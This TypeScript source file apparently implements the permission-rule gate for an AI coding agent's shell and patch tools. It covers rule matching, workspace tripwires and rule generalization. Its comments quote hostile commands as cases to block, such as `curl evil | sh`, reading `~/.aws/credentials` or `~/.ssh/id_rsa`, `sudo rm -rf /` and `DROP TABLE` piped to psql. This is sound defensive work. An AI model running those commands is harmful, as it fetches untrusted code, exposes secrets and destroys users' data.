/** Index of the `)` that closes the `(` at `open` (honoring nesting), or -1 if unbalanced. */
function matchClosingParen(s: string, open: number): number {
  let depth = 0
  for (let i = open; i < s.length; i++) {
    if (s[i] === '(') depth += 1
    else if (s[i] === ')') {
      depth -= 1
      if (depth === 0) return i
    }
  }
  return -1
}

/** Directory-change builtins: their only effect is the cwd. */
const CWD_BUILTINS = new Set(['cd', 'pushd', 'popd'])

/**
 * Whether a sub-command runs a directory-change builtin (`cd`/`pushd`/`popd`), judged on
 * the word bash runs: `"cd"k` is the program `cdk`, while `\cd` and `$'cd'` are `cd`.
 */
function isCwdOnly(command: string): boolean {
  const first = tokenizeShellCommand(command)[0]
  return first !== undefined && CWD_BUILTINS.has(first)
}

/**
 * A character that makes bash expand, split, or redirect a word (`$`, a backtick, a
 * glob, a brace, an operator, a `#` comment), or that a word holds only when it was
 * quoted or escaped (a blank, a backslash, a quote).
 */
const SHELL_EXPANDING_CHAR = /[\s$`*?[\]{}()<>|&;!#\\'"]/

/**
 * Whether a `cd` or `pushd`, given as bash words, names the directory it moves to in
 * its words alone: exactly one argument after any `--` (and `-L` / `-P` on `cd`), with
 * nothing bash would expand. Otherwise bash takes the directory from somewhere the
 * escape check can't see: a bare `cd` goes to `$HOME`; `cd -` and `~-` to `$OLDPWD`;
 * `~+` is `$PWD` and `~user` another home; `$PWD/..` and a substitution expand; `.[.]`
 * and `{..,}` expand to `..`; and a `popd`, or a `pushd` with no directory, takes one
 * off the directory stack. While `CDPATH` is set, bash looks a relative name up there
 * before the cwd, so only a name led by `/`, `./`, or `../` (or `.`, `..`, `~`) counts.
 */
function namesItsDirectory(words: string[]): boolean {
  const [prog, ...args] = words
  if (prog !== 'cd' && prog !== 'pushd') return false
  let i = 0
  for (; args[i]?.startsWith('-'); i++) {
    if (args[i] === '--') {
      i++
      break
    }
    if (prog !== 'cd' || !/^-[LP]+$/.test(args[i])) return false // `-`, `-n`, `-1`, …
  }
  if (args.length - i !== 1) return false
  const dir = args[i]
  if (!dir || /^[-+]/.test(dir) || SHELL_EXPANDING_CHAR.test(dir)) return false
  if (dir.startsWith('~') && dir !== '~' && !dir.startsWith('~/')) return false
  return !process.env.CDPATH || /^(?:\/|~|\.\.?(?:\/|$))/.test(dir)
}

/**
 * Whether a sub-command is a directory change {@link matchShellRule} may skip: a `cd` or
 * `pushd` that {@link namesItsDirectory}, into a directory the escape check finds
 * inside `roots` (a relative one is read against the workspace root, as that check
 * reads every relative path). Without `roots`, only the first half is judged. Never one
 * a substitution was lifted out of (see {@link ShellSegment.lifted}): its output joins
 * the directory (`cd $(echo ~/).ssh`, `cd src$(echo /../..)`) where no check sees it.
 */
function isWorkspaceCwdChange(segment: ShellSegment, roots?: string[]): boolean {
  if (segment.lifted) return false
  const command = normalizeShellCommand(segment.text)
  if (!namesItsDirectory(tokenizeShellCommand(command))) return false
  return roots === undefined || !shellReferencesExternalPath(command, roots)
}

/**
 * Resolve rules for a `run_shell` call across ALL its sub-commands: any deny denies;
 * `allow` only when EVERY gated sub-command is allowed (so `git status*` never approves
 * `git status && curl evil | sh`); else `ask` if one asked, or null (the policy decides).
 *
 * An unmatched `cd`/`pushd` that provably lands in the workspace (its words name a
 * directory inside it, {@link isWorkspaceCwdChange}) is skipped, so `npm install` covers
 * `cd /repo && npm install`. Any other directory change stays gated: one that escapes
 * (`cd ~/.ssh && <allowed>` still prompts) or lands where no check can see (bare `cd`,
 * `cd -`, `popd`, `cd $PWD/..`, `cd .[.]`). A command of only skipped `cd`s falls through
 * to the policy; a deny on the `cd` still denies.
 */
export function matchShellRule(
  rules: PermissionRule[],
  command: string,
  roots: string[] = []
): PermissionRule['action'] | null {
  let allAllow = true
  let anyAsk = false
  let sawGated = false
  for (const seg of shellSegments(command)) {
    const action = matchOneShell(rules, seg.text)
    if (action === 'deny') return 'deny' // a denied sub-command denies the whole call
    // A directory change that provably stays in the workspace is plumbing, not a gated command.
    if (action == null && isWorkspaceCwdChange(seg, roots)) continue
    sawGated = true
    if (action === 'allow') continue
    if (action === 'ask') anyAsk = true
    allAllow = false // 'ask' or unmatched — not auto-approvable
  }
  if (!sawGated) return null // only directory changes — let the policy decide
  if (allAllow) return 'allow'
  return anyAsk ? 'ask' : null
}

/** A shell pattern with its `*` wildcards taken out: the command text it names itself. */
function patternWithoutStars(match: string): string {
  return match.replaceAll('*', ' ').replace(/\s+/g, ' ').trim()
}

/**
 * How the allow rules stand toward a command's tripwires (leaving the workspace, see
 * {@link shellReferencesExternalPath}; throwing away work, see {@link shellDiscardsWork}):
 * `none` when no sub-command trips one on its own, `covered` when every sub-command
 * that does has an allow rule that names what it trips, else `uncovered`. See
 * {@link shellAllowCoversTripwires}.
 */
function tripwireCoverage(
  rules: PermissionRule[],
  command: string,
  roots: string[],
  pathExists?: (p: string) => boolean
): 'none' | 'covered' | 'uncovered' {
  let tripped = false
  const gated: string[] = []
  const shellAllow = (r: PermissionRule): boolean =>
    r.action === 'allow' && (!r.tool || r.tool === '*' || r.tool === 'run_shell')
  for (const seg of shellSegments(command)) {
    if (isWorkspaceCwdChange(seg, roots)) continue
    gated.push(seg.text)
    const t = segmentTripwires(seg.text, roots, pathExists)
    if (!t.escapes && !t.secretRead && !t.discards && !t.controlWrite && !t.secretWrite) continue
    tripped = true
    const named = rules.some((r) => {
      if (!shellAllow(r) || !shellAllowHits(r, seg.text)) return false
      if (r.exact) return true
      const own = segmentTripwires(patternWithoutStars(r.match ?? ''), roots, pathExists)
      return (
        (!t.escapes || own.escapes) &&
        (!t.secretRead || own.secretRead) &&
        (!t.discards || own.discards) &&
        (!t.controlWrite || own.controlWrite) &&
        (!t.secretWrite || own.secretWrite)
      )
    })
    if (!named) return 'uncovered'
  }
  if (tripped) return 'covered'
  // No sub-command trips on its own, but the whole line does (a destructive statement
  // piped or fed by a here-document to a database client, see shellDiscardsWork): only
  // exact rules for every sub-command, which "Always allow" saves for such a line (see
  // shellRuleEntries), name it.
  if (lineOnlyTripwire(command, roots, pathExists) && gated.length > 0) {
    return gated.every((text) => rules.some((r) => shellAllow(r) && r.exact === true && shellAllowHits(r, text)))
      ? 'covered'
      : 'uncovered'
  }
  return 'none'
}

/**
 * The tripwires one shell sub-command (or a rule pattern's own text) sets off by
 * itself: leaving the workspace, reading a secret store (see
 * {@link shellReadsSecretStore}, read from the first root), throwing away work, and
 * writing an in-project control file or a credential file (see
 * {@link shellWritesProtectedPath} and {@link shellWritesSensitivePath}). Each asks in
 * every mode short of an allow rule that names it, so a prefix saved from some other
 * command (`npm run`, `cat`, or `*`) is never consent to `npm run x > .husky/pre-push`,
 * `cat ~/.aws/credentials`, or `cp x .env`.
 */
function segmentTripwires(
  text: string,
  roots: string[] | undefined,
  pathExists?: (p: string) => boolean
): { escapes: boolean; secretRead: boolean; discards: boolean; controlWrite: boolean; secretWrite: boolean } {
  return {
    escapes: roots !== undefined && shellReferencesExternalPath(text, roots),
    secretRead: roots !== undefined && roots.length > 0 && shellReadsSecretStore(text, roots, roots[0]!),
    discards: shellDiscardsWork(text, pathExists),
    // Control files are found under the roots; without them none is named.
    controlWrite: roots !== undefined && roots.length > 0 && shellWritesProtectedPath(text, roots),
    secretWrite: shellWritesSensitivePath(text)
  }
}

/**
 * Whether a whole command line leaves the workspace or throws away work while none of
 * its sub-commands does so on its own (see {@link tripwireCoverage}).
 */
function lineOnlyTripwire(command: string, roots: string[] | undefined, pathExists?: (p: string) => boolean): boolean {
  const line = segmentTripwires(command, roots, pathExists)
  if (!line.escapes && !line.discards) return false
  return shellSegments(command).every((seg) => {
    const t = segmentTripwires(seg.text, roots, pathExists)
    return !t.escapes && !t.discards && !t.controlWrite && !t.secretWrite
  })
}

/**
 * Whether the allow rules approving `command` also cover the tripwires it sets off, so
 * an allow may skip the every-mode prompt. Needed because a saved prefix (`git push`,
 * `git diff`) would otherwise cover `git push --force` or
 * `git diff --no-index /dev/null ~/.ssh/id_rsa`.
 *
 * Each tripping sub-command (a workspace `cd` aside) needs an `exact` allow, or one whose
 * pattern without its `*` trips the same check (`git push --force*`, `cat ~/.ssh/*`); a
 * bare `*` names nothing. If no sub-command trips on its own (the whole line or an
 * outside cwd tripped), returns false.
 */
export function shellAllowCoversTripwires(
  rules: PermissionRule[],
  command: string,
  roots: string[],
  pathExists?: (p: string) => boolean
): boolean {
  return tripwireCoverage(rules, command, roots, pathExists) === 'covered'
}

/**
 * Resolve permission rules for a call: a matching deny wins wherever it sits, else the
 * first matching allow or ask, or null when no rule matches (caller falls back to the
 * approval policy). For
 * `run_shell`, the command is split into its chained sub-commands and an `allow`
 * is honored only when every one is allowed (see {@link matchShellRule}).
 */
export function matchRule(
  rules: PermissionRule[] | undefined,
  toolName: string,
  subject: string,
  roots: string[] = []
): PermissionRule['action'] | null {
  if (!rules?.length) return null
  if (toolName === 'run_shell') return matchShellRule(rules, subject, roots)
  if (toolName === 'apply_patch') return matchPatchRule(rules, subject, roots)
  return matchOne(rules, toolName, subject, roots)
}

/**
 * Resolve rules for an `apply_patch` call against every file it touches, the way
 * {@link matchShellRule} treats a compound command: a denied file denies the patch,
 * an `ask` on any file asks, and an `allow` is honored only when every file is allowed,
 * so one allowed file can't carry the others past a rule or the approval policy.
 */
function matchPatchRule(
  rules: PermissionRule[],
  subject: string,
  roots: string[]
): PermissionRule['action'] | null {
  const paths = patchSubjectPaths(subject)
  if (paths.length <= 1) return matchOne(rules, 'apply_patch', paths[0] ?? '', roots)
  let allAllow = true
  let anyAsk = false
  for (const path of paths) {
    const action = matchOne(rules, 'apply_patch', path, roots)
    if (action === 'deny') return 'deny'
    if (action === 'ask') anyAsk = true
    if (action !== 'allow') allAllow = false
  }
  if (allAllow) return 'allow'
  return anyAsk ? 'ask' : null
}

/** A leading `VAR=value` env-assignment token, which precedes the real program. */
const ENV_ASSIGN = /^[A-Za-z_][A-Za-z0-9_]*=/

/** A bare sub-command verb like `status` or `install` — not a flag, path, or value. */
const SUBCOMMAND_VERB = /^[a-z][a-z0-9:._-]*$/i

/**
 * Command wrappers whose second token is itself a program, not a sub-command verb.
 * Generalizing `<wrapper> <program>` to a two-token prefix would broaden a specific
 * "Always allow" into a blanket pass — e.g. `sudo rm -rf /tmp/build` collapsing to a
 * `sudo rm` rule that then auto-approves `sudo rm -rf /`. These stay verbatim.
 */
const COMMAND_WRAPPERS = new Set([
  'sudo',
  'doas',
  'env',
  'xargs',
  'nohup',
  'timeout',
  'time',
  'nice',
  'ionice',
  'stdbuf',
  'setsid',
  'command',
  'exec',
  'watch'
])

/** Programs that just slice their input, collapsed by {@link isCountOnlyPager}. */
const PAGERS = new Set(['head', 'tail'])

/** A head/tail count: `-30`, `+5`, `-n30`, `-c+5`, `--lines=30`, with optional size suffix. */
const PAGER_COUNT_FLAG = /^(?:[-+]\d+|-[nc][+-]?\d+[a-z]*|--(?:lines|bytes)=[+-]?\d+[a-z]*)$/i
const PAGER_COUNT_VALUE = /^[+-]?\d+[a-z]*$/i
/** head/tail flags that take no value and touch no file. */
const PAGER_BARE_FLAGS = new Set(['-q', '-v', '--quiet', '--silent', '--verbose'])

/** Whether `tokens` is `head`/`tail` with only count/quiet flags and no file operand. */
function isCountOnlyPager(tokens: string[]): boolean {
  if (!PAGERS.has(tokens[0])) return false
  for (let i = 1; i < tokens.length; i++) {
    const t = tokens[i]
    if (PAGER_COUNT_FLAG.test(t) || PAGER_BARE_FLAGS.has(t)) continue
    // `-n 30` / `--lines 30`: the flag's value is the next token.
    if (['-n', '-c', '--lines', '--bytes'].includes(t) && PAGER_COUNT_VALUE.test(tokens[i + 1] ?? '')) {
      i += 1
      continue
    }
    return false // a file operand, redirect, or flag we don't model: keep exact
  }
  return true
}

/**
 * The pattern(s) "Always allow" persists for a `run_shell` call: generalized
 * per-sub-command prefixes, so near-identical commands share a rule. Never empty; allow
 * only (a deny is stored as typed).
 *
 * - Split like the matcher; a `cd` it skips ({@link isWorkspaceCwdChange}) is dropped.
 *   Any other directory change (bare `cd`, `cd -`, `popd`, `cd $DIR`, a `cd` out of
 *   `roots`) is kept and saved exact. Without `roots` (rule cleanup), a `cd` naming its
 *   directory is dropped.
 * - `<program> <verb> …` with a bare-word verb becomes `<program> <verb>`.
 * - Kept verbatim (never broadened to `cat`/`rm`/`sudo rm`): a lone program, a flag or
 *   path second token, an env prefix (also `F"OO"=1`), a {@link COMMAND_WRAPPERS}
 *   wrapper, a program holding `*` (its prefix would glob other programs), and a
 *   program whose quoting the prefix would drop (`"my tool" status`). Program and verb
 *   are bash's words, so `\sudo rm -rf x` stays verbatim and `"cd"k` is `cdk`.
 * - A verbatim pattern has only unquoted blanks collapsed ({@link shellRuleText}); one
 *   holding `*` is saved exact ({@link shellAllowRule}).
 * - `head`/`tail` with only count flags becomes the bare program; one with a file stays.
 * - Saved verbatim and exact, since a prefix never covers them: a sub-command that trips
 *   a tripwire on its own ({@link shellReferencesExternalPath} given `roots`,
 *   {@link shellDiscardsWork}), and one that runs an arbitrary command
 *   ({@link runsArbitraryCommand}: shells, `eval`, `ssh`, `watch`, container `run`/`exec`;
 *   `ssh myhost` would allow `ssh myhost 'anything'`).
 */
export function shellRulePatterns(command: string, roots?: string[], pathExists?: (p: string) => boolean): string[] {
  return shellRuleEntries(command, roots, pathExists).map((e) => e.match)
}

/**
 * The patterns {@link shellRulePatterns} returns, each with whether it must be saved
 * exact for a reason its text alone doesn't show (it sets off a tripwire, or runs an
 * arbitrary command; see {@link shellAllowRule} for the reasons it does show).
 */
function shellRuleEntries(
  command: string,
  roots?: string[],
  pathExists?: (p: string) => boolean
): Array<{ match: string; exact: boolean }> {
  const patterns = new Map<string, boolean>()
  const add = (match: string, exact: boolean): void => {
    patterns.set(match, exact || patterns.get(match) === true)
  }
  // A line that trips only as a whole (`echo "DROP TABLE x" | psql db`) has each of its
  // sub-commands saved exact: a `psql db` prefix would allow any script fed to it, and
  // only exact rules for every piece cover the line (see tripwireCoverage).
  const wholeLine = lineOnlyTripwire(command, roots, pathExists)
  for (const seg of shellSegments(command)) {
    const text = shellRuleText(seg.text)
    const tokens = tokenizeShellCommand(text)
    const prog = tokens[0]
    // An empty program (`'' rm -rf x`) is still a sub-command to cover, not one to drop.
    if (prog === undefined || isWorkspaceCwdChange(seg, roots)) continue
    const verb = tokens[1]
    const t = segmentTripwires(seg.text, roots, pathExists)
    const trips = wholeLine || t.escapes || t.discards || t.controlWrite || t.secretWrite
    if (trips || runsArbitraryCommand(tokens)) {
      add(text, true)
    } else if (CWD_BUILTINS.has(prog)) {
      add(text, false)
    } else if (isCountOnlyPager(tokens)) {
      add(prog, false)
    } else if (
      !ENV_ASSIGN.test(prog) &&
      !COMMAND_WRAPPERS.has(prog) &&
      !holdsShellStar(prog) &&
      verb &&
      SUBCOMMAND_VERB.test(verb) &&
      shellAllowMatches(`${prog} ${verb}`, text)
    ) {
      add(`${prog} ${verb}`, false)
    } else {
      add(text, false)
    }
  }
  if (patterns.size === 0) add(shellRuleText(command), false)
  return [...patterns].map(([match, exact]) => ({ match, exact }))
}

/** `docker`/`podman` and `kubectl` verbs that run a workload the rest of the line picks. */
const CONTAINER_RUN_VERBS: Record<string, ReadonlySet<string>> = {
  docker: new Set(['run', 'exec']),
  podman: new Set(['run', 'exec']),
  kubectl: new Set(['exec', 'run', 'debug'])
}

/**
 * Whether a sub-command (bash words) hands what follows to something that runs it, so
 * its two-token prefix would allow any command: a shell or `su` ({@link SHELL_PROGRAMS}),
 * a word-joining runner ({@link JOINED_COMMAND_PROGRAMS}), or a container/pod
 * `run`/`exec` (also `docker container run`, `docker compose exec`). `VAR=value` words
 * are skipped, and behind a {@link COMMAND_WRAPPERS} wrapper every later word is tried
 * as the program, since wrapper options (`sudo -u x`) aren't modelled; over-reading only
 * saves a rule exact.
 */
function runsArbitraryCommand(tokens: string[]): boolean {
  let i = 0
  while (i < tokens.length && ENV_ASSIGN.test(tokens[i]!)) i++
  const base = (t: string): string => t.slice(t.lastIndexOf('/') + 1)
  // A wrapper that is itself a runner (`watch` joins its words and hands them to
  // `sh -c`) counts before its arguments are looked through.
  if (runsArbitraryCommandAt(tokens, i)) return true
  if (i < tokens.length && COMMAND_WRAPPERS.has(base(tokens[i]!))) {
    for (let j = i + 1; j < tokens.length; j++) if (runsArbitraryCommandAt(tokens, j)) return true
    return false
  }
  return runsArbitraryCommandAt(tokens, i)
}

/** {@link runsArbitraryCommand} for the program at `tokens[i]`. */
function runsArbitraryCommandAt(tokens: string[], i: number): boolean {
  const prog = tokens[i]
  if (prog === undefined) return false
  const base = prog.slice(prog.lastIndexOf('/') + 1)
  if (SHELL_PROGRAMS.has(base) || JOINED_COMMAND_PROGRAMS.has(base)) return true
  // Own keys only: every later word is read here, and `constructor` is not a runner.
  const verbs = Object.hasOwn(CONTAINER_RUN_VERBS, base) ? CONTAINER_RUN_VERBS[base] : undefined
  if (!verbs) return false
  const [verb, next] = [tokens[i + 1], tokens[i + 2]]
  if (verb !== undefined && verbs.has(verb)) return true
  return (verb === 'container' || verb === 'compose') && next !== undefined && verbs.has(next)
}

/**
 * Whether a shell pattern holds a `*` that an allow would read as its wildcard: one
 * written out, or one a `$'...'` escape spells (`rm $'\x2a'`).
 */
function holdsShellStar(s: string): boolean {
  return s.includes('*') || literalShellUnits(s).some(isShellStarUnit)
}

/**
 * The `run_shell` allow rule saved for one pattern from {@link shellRulePatterns}. It is
 * `exact` when the pattern holds `*` ({@link holdsShellStar}; as a wildcard, approving
 * `rm *` would allow `rm -rf ~`), is a directory change (`cd` would cover every `cd`), or
 * `forceExact` is set ({@link shellRuleEntries}). Otherwise a prefix rule.
 */
function shellAllowRule(match: string, forceExact = false): PermissionRule {
  return forceExact || holdsShellStar(match) || isCwdOnly(match)
    ? { action: 'allow', tool: 'run_shell', match, exact: true }
    : { action: 'allow', tool: 'run_shell', match }
}

/**
 * The `scheme://host[:port]` an http(s) URL is served from, lowercased, or null. No
 * userinfo, path, query, or fragment, and never a `*` (which a rule would read as a
 * wildcard), so an allow saved from it covers that one origin.
 */
function urlOrigin(url: string): string | null {
  try {
    const u = new URL(url)
    if (u.protocol !== 'http:' && u.protocol !== 'https:') return null
    const origin = u.origin.toLowerCase()
    return origin.includes('*') ? null : origin
  } catch {
    return null
  }
}

/** The argument(s) {@link permissionSubject} reads a tool's subject from. */
function subjectArgKeys(toolName: string): string[] {
  if (toolName === 'run_shell') return ['command']
  if (toolName === 'web_fetch') return ['url']
  if (toolName === 'web_search') return ['query']
  if (toolName.startsWith('mcp__')) return []
  return ['path', 'pattern']
}

/**
 * The rule(s) an "Always allow" / "Always deny" persists, each for the call's own tool.
 *
 * - `run_shell` allow: {@link shellRulePatterns} (with `roots`), exact where
 *   {@link shellAllowRule} says; a shell deny stays as typed.
 * - Other allows are `exact`: as a glob, a model-chosen path (`*`, a directory) would widen.
 * - `apply_patch`: one rule per touched file. A patch naming no file, or any allow whose
 *   subject arg is blank, stores nothing (the only pattern left, `*`, covers everything).
 * - `web_fetch` allow: the URL's origin as a prefix rule ({@link patternMatches}); none
 *   for a non-http(s) origin or one holding `*`. `web_search` allow: `*` (one provider).
 * - A deny stores the subject as a glob (only tightens); a tool with no subject arg, `*`.
 */
export function persistedRules(
  action: 'allow' | 'deny',
  toolName: string,
  args: Record<string, unknown>,
  roots?: string[],
  pathExists?: (p: string) => boolean
): PermissionRule[] {
  const exact = action === 'allow' && toolName !== 'run_shell'
  const rule = (match: string): PermissionRule =>
    exact ? { action, tool: toolName, match, exact: true } : { action, tool: toolName, match }
  if (toolName === 'apply_patch') return patchSubjectPaths(permissionSubject(toolName, args)).map(rule)
  if (action === 'allow' && toolName === 'web_search') return [{ action, tool: toolName, match: '*' }]
  if (action === 'allow' && toolName === 'web_fetch') {
    const origin = urlOrigin(permissionSubject(toolName, args))
    return origin ? [{ action, tool: toolName, match: origin }] : []
  }
  const subject = permissionSubject(toolName, args)
  if (subject.trim()) {
    if (action === 'allow' && toolName === 'run_shell') {
      return shellRuleEntries(subject, roots, pathExists).map((e) => shellAllowRule(e.match, e.exact))
    }
    return [rule(subject)]
  }
  if (action === 'allow' && subjectArgKeys(toolName).some((k) => typeof args[k] === 'string')) return []
  return [{ action, tool: toolName, match: subject || '*' }]
}

/**
 * Whether `rules` already resolve `sample` to ALLOW, so "Always allow" can skip saving a
 * redundant rule. Pass the gate's `roots` so relative paths resolve the same way.
 *
 * For `run_shell`, a tripping sample counts only if the rules cover the tripwire too
 * ({@link shellAllowCoversTripwires}); without `roots` every absolute path reads as
 * outside, which only keeps a rule. If `line` (the whole command) trips only as a whole,
 * only an identical exact allow counts: a `psql db` prefix doesn't cover the line.
 */
export function alreadyAllowedAsRule(
  rules: PermissionRule[],
  toolName: string,
  sample: string,
  roots: string[] = [],
  pathExists?: (p: string) => boolean,
  line?: string
): boolean {
  if (toolName === 'run_shell') {
    if (line !== undefined && lineOnlyTripwire(line, roots, pathExists)) {
      return rules.some(
        (r) =>
          r.action === 'allow' &&
          r.exact === true &&
          (!r.tool || r.tool === '*' || r.tool === 'run_shell') &&
          shellAllowHits(r, sample)
      )
    }
    return matchOneShell(rules, sample) === 'allow' && tripwireCoverage(rules, sample, roots, pathExists) !== 'uncovered'
  }
  return matchOne(rules, toolName, sample, roots) === 'allow'
}

/** Shell allow patterns that can never match a real command (see cleanupPermissionRules). */
const DEAD_SHELL_FRAGMENT = /^\d+$|[<>]$/

/**
 * A dead fragment, pure scaffolding (`done`, `fi`, `for f`) that the splitter now
 * strips before matching, or a pattern ending in a lone backslash (which an allow never
 * matches, see {@link shellAllowMatches}), so the rule can no longer match anything.
 */
function isDeadShellPattern(match: string): boolean {
  const m = match.trim()
  return DEAD_SHELL_FRAGMENT.test(m) || (m !== '' && stripShellScaffolding(m) === '') || endsInLoneBackslash(match)
}

/**
 * Tidy a rule list for Settings' "Clean up rules". Pure and order-stable; deny, ask, and
 * non-shell rules are kept verbatim (exact duplicates dropped). For `run_shell` allows:
 *
 * - Each is re-generalized via {@link shellRulePatterns} (`git status -s` becomes
 *   `git status`, the one broadening), unless that would newly cover a deny.
 * - One that splits into several sub-commands (a chain, or a substitution lifted out:
 *   `rm -rf $(cat list)` would leave the prefix `rm -rf`) stays whole unless every piece
 *   is already allowed by another allow that comes first or that no deny/ask overlaps (a
 *   prefix piece needs a plain prefix allow). A workspace `cd` is no piece.
 * - Allows covered by an earlier kept allow, or by a later broader prefix allow with no
 *   overlapping deny/ask, are dropped, as are dead fragments ({@link isDeadShellPattern}:
 *   `… 2>`, a bare fd number, pure scaffolding); `do wc` becomes `wc`.
 * - `exact` rules stay exact and never count as covering a broader rule. A piece holding
 *   `*` is saved exact ({@link shellAllowRule}); a rule that is already its own glob
 *   (`rm *`) is left alone, since a typed glob and a saved one read the same.
 *
 * So the result never allows a command the input didn't, beyond that generalization.
 */
export function cleanupPermissionRules(rules: PermissionRule[]): PermissionRule[] {
  const overlapsAny = (gates: PermissionRule[], pattern: string): boolean =>
    gates.some((d) => {
      if (d.tool && d.tool !== '*' && d.tool !== 'run_shell') return false
      const deny = (d.match ?? '').trim()
      if (!deny) return false
      // A generalized allow covers `pattern` AND `pattern <args…>`. Keep the rule exact
      // if a deny's command-set overlaps EITHER, so broadening an allow can never open a
      // hole a narrower deny was guarding. A one-directional literal test (does the
      // allow-prefix match the deny's text) misses wildcard denies like `* --force*`,
      // which overlap the prefix `git push` only on the extended `git push --force …`.
      return globsIntersect(deny, pattern) || globsIntersect(deny, `${pattern} *`)
    })
  const denies = rules.filter((r) => r.action === 'deny')
  const gates = rules.filter((r) => r.action !== 'allow')
  const wouldShadowDeny = (pattern: string): boolean => overlapsAny(denies, pattern)
  const isShellAllow = (r: PermissionRule): boolean => r.action === 'allow' && r.tool === 'run_shell'
  // Whether one shell allow other than rules[at] already allows every command `e` does.
  // A prefix `e` needs a plain prefix allow it extends: an exact rule or a glob can match
  // its text and still miss `e <args…>`. That allow must come first, or no deny/ask may
  // overlap `e`: put in rules[at]'s place, `e` would answer before a gate that sat
  // between the two.
  const grantedElsewhere = (e: PermissionRule, at: number): boolean => {
    const m = e.match ?? ''
    return rules.some(
      (o, j) =>
        j !== at &&
        isShellAllow(o) &&
        (e.exact || (!o.exact && !holdsShellStar(o.match ?? '') && !holdsShellStar(m))) &&
        alreadyAllowedAsRule([o], 'run_shell', m) &&
        (j < at || !overlapsAny(gates, m))
    )
  }
  const out: PermissionRule[] = []
  const seen = new Set<string>()
  // NUL separates the fields because it cannot appear in any of them. Write it as an
  // escape, never as a raw byte: a literal NUL makes grep and ripgrep treat the whole
  // file as binary and skip it.
  const key = (r: PermissionRule): string =>
    `${r.action}\u0000${r.tool}\u0000${r.match}\u0000${r.exact ? 'exact' : ''}`
  for (const [i, r] of rules.entries()) {
    if (isShellAllow(r) && isDeadShellPattern(r.match ?? '')) continue
    let expanded: PermissionRule[] = [r]
    if (isShellAllow(r) && !r.exact) {
      const entries = shellRuleEntries(r.match ?? '')
      const pats = entries.map((e) => e.match)
      const own = shellRuleText(r.match ?? '')
      const pieces = entries.map((e) =>
        e.match === own ? { ...r, match: e.match } : { ...r, ...shellAllowRule(e.match, e.exact) }
      )
      // Saved apart, the commands a chain runs, or a substitution's body and the command
      // it was lifted out of, would each be allowed on their own.
      const splits = pats.length > 1 || SHELL_SUBSTITUTION_OPENER.test(joinLineContinuations(r.match ?? ''))
      // Keep the rule as it is if generalizing it could shadow a narrower deny, or if it
      // splits into pieces the other rules don't already allow.
      const keep = pats.some(wouldShadowDeny) || (splits && !pieces.every((e) => grantedElsewhere(e, i)))
      expanded = keep ? [r] : pieces
    }
    for (const e of expanded) {
      if (seen.has(key(e))) continue
      // The coverage test matches e's pattern as one subject, which only proves an
      // exact rule redundant: a broader e also covers what lies past that subject.
      const priorAllows = out.filter((x) => x.action === 'allow' && (e.exact || !x.exact))
      if (e.action === 'allow' && alreadyAllowedAsRule(priorAllows, e.tool, e.match ?? '')) continue
      seen.add(key(e))
      out.push(e)
    }
  }
  // The pass above only sees EARLIER rules, so `ls -la "dir"` saved before `ls -la`
  // survives it. Drop such a rule when a remaining allow covers both the pattern and its
  // extensions (it was a prefix rule) and no deny/ask overlaps it. Globs are left alone:
  // two probe strings can't prove one glob covers another.
  const kept = [...out]
  for (const r of out) {
    if (!isShellAllow(r)) continue
    const m = trimShellBlanks(r.match ?? '')
    if (!m || /[*?[]/.test(m) || overlapsAny(gates, m)) continue
    const covered = kept.some(
      (o) =>
        o !== r &&
        isShellAllow(o) &&
        alreadyAllowedAsRule([o], 'run_shell', m) &&
        alreadyAllowedAsRule([o], 'run_shell', `${m} x`)
    )
    if (covered) kept.splice(kept.indexOf(r), 1)
  }
  return kept
}
